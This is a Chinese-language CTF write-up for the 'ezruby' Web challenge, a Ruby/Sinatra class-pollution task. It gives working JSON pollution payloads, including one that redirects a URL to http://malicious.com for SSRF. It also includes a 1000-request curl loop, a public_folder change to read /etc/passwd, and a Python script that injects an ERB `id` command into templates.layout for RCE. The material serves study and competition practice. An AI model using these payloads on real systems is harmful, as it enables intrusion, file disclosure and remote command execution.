---
赛事: 第二届“长城杯”（2024，暨第十八届 CISCN 创新实践能力赛）
年份: 2024
阶段: 初赛
题目: ezruby
方向: Web
来源: https://rina.icu/posts/ezruby-ciscn-great-wall-cup-2025-qualifier-writeup/ ；附件 https://github.com/CTF-Archives/2024-CCB-CISCN-Quals
抓取时间: 2026-12-13
完整度: 完整
---

# ezruby（Web · 长城杯 2024 初赛）

## 题面

> 都是web手，谁还不会点ruby呢？

解出 1 队，分值 500。附件 `attachments/ezruby.zip` 内为 `main.rb`（3071 B）。

## 附件源码要点

本地解包 `attachments/ezruby.zip` 得到 `main.rb`，与公开 WP 引用的源码逐行一致：

- `class Person`：类变量 `@@url = "http://default-url.com"`，`self.url` 返回它。
- `Person#merge_with(additional)` 调用 `recursive_merge(self, additional)`。
- `recursive_merge(original, additional, current_obj = original)` 遍历 `additional.each do |key, value|`：
  - 值是 Hash 且 `current_obj.respond_to?(key)` → `next_obj = current_obj.public_send(key)` 后递归；
  - 值是 Hash 但对象不响应 key → `current_obj.instance_variable_set("@#{key}", Object.new)` + `current_obj.singleton_class.attr_accessor key`；
  - 值非 Hash → Hash 走 `current_obj[key] = value`，否则 `instance_variable_set` + `singleton_class.attr_accessor`。
- `class JSONMergerApp < Sinatra::Base`：`set :bind, '0.0.0.0'`、`set :port, '8888'`。
- `post '/merge'`：`j_str = request.body.read`，`return "try try try" if j_str.include?("\\") || j_str.include?("h")`，然后 `JSON.parse(j_str, symbolize_names: true)` 交给 `user.merge_with(json_input)`。
- `get '/launch-curl-command'`：`Net::HTTP.get_response(URI(Person.url))`（可被污染成 SSRF 触发器）。
- `get '/sign_with_subclass_key'`：返回 `KeySigner.signing_key` 与签名结果（污染回显点）。
- `get '/check-infected-vars'`：回显 `Person.url` 与 `KeySigner.signing_key`（污染验证点）。
- `get('/')`：`erb :hello`。

## 分析：Ruby 类变量污染（class pollution）

`recursive_merge` 里方法名与属性名完全来自请求 JSON 的 key，且用 `public_send(key)` 调用无参方法，因此可以把整条 Ruby 对象图当成“可写路径”走下去：`user.class` → `User` 的 Class 对象，`.superclass` → `Person` 的 Class 对象，再对 Class 对象 `instance_variable_set("@url", ...)` 就是改类变量 `@@url`。

第一步污染 `Person.@@url`：

```json
{"class":{"superclass":{"url":"http://malicious.com"}}}
```

打完后 `GET /check-infected-vars` 回显的 `user_url` 变成注入值，`GET /launch-curl-command` 会让服务器去请求它。

## 分析：任意类的类污染

`Object.subclasses` 返回所有子类的数组，而数组的 `sample` 是无参方法，可以经 `public_send("sample")` 随机取一个元素。于是用

```json
{"class":{"superclass":{"superclass":{"subclasses":{"sample":{"signing_key":"injected-signing-key"}}}}}}
```

反复打 1000 次，总有若干次 `sample` 抽到 `KeySigner`，把它的 `@@signing_key` 改掉。验证方式是 `GET /check-infected-vars` 看 `signing_key` 是否变化。

批量脚本：

```bash
for i in {1..1000}; do
  curl -X POST -H "Content-Type: application/json" \
    -d '{"class":{"superclass":{"superclass":{"subclasses":{"sample":{"signing_key":"injected-signing-key"}}}}}}' \
    http://TARGET:8888/merge --silent > /dev/null
done
curl http://TARGET:8888/check-infected-vars
```

## 分析：改 public_folder 做 LFI

Sinatra 的静态目录由 `public_folder` 决定。`set` 内部用 `define_singleton` 在 `singleton_class` 上定义属性，所以 `JSONMergerApp.public_folder` 是可达的。套两层 `subclasses.sample`（第一层拿 `Sinatra::Base`，第二层拿 `JSONMergerApp`）把它改成 `/`：

```json
{"class":{"superclass":{"superclass":{"subclasses":{"sample":{"subclasses":{"sample":{"public_folder":"/"}}}}}}}}
```

之后直接请求 `/etc/passwd` 之类的绝对路径即可读文件。原文作者注明：只套一层（直接污染 `Sinatra::Base`）实测静态目录失效（`JSONMergerApp` 的 `public_folder` 消失、`static` 变 false），必须套两层。

## 分析：污染 templates.layout 达成 RCE

`/merge` 会拒绝含 `h` 与 `\` 的请求体，所以不能直接污染 `templates[:hello]`（`hello` 含 `h`，且 ERB 需要 `<% %>` 里的转义）。改从 layout 走：`render` 在渲染完模板后会再渲染 `@default_layout`，也就是 `:layout` 属性。

```python
import json, requests
url = "http://TARGET:8888/merge"
infected = {"templates": {"layout": "<%= `id` %>"}}
payload = ('{"class":{"superclass":{"superclass":{"subclasses":{"sample":'
           '{"subclasses":{"sample":' + json.dumps(infected) + '}}}}}}}')
for i in range(1000):
    requests.post(url, headers={"Content-Type": "application/json"}, data=payload)
```

污染成功后访问 `GET /` 触发渲染，命令被执行。原文作者提示场上第一支解出的队伍读到的 flag 内容是 `plz rce`。

## 复现脚本

见 `solve.py`：封装“批量污染 + 回显验证 + 触发”三步，把 `TARGET` 换成题目实例地址即可。

## 来源与可信度

- 题解正文：<https://rina.icu/posts/ezruby-ciscn-great-wall-cup-2025-qualifier-writeup/>（页面标题自标 “CISCN/长城杯 2025 初赛”，但其中贴出的 `main.rb` 与本仓库 `attachments/ezruby.zip` 内的 `main.rb` 逐行一致，`/merge` 的 `include?("\\") || include?("h")` 过滤、`/launch-curl-command`、`/sign_with_subclass_key`、`/check-infected-vars` 路由全部对应，故判定为本题题解；页面自标年份存疑，此处照实记录）。
- 附件：`https://github.com/CTF-Archives/2024-CCB-CISCN-Quals` → `attachments/ezruby.zip`。
- 该 WP 未给出最终 flag 明文，本文不编造 flag。
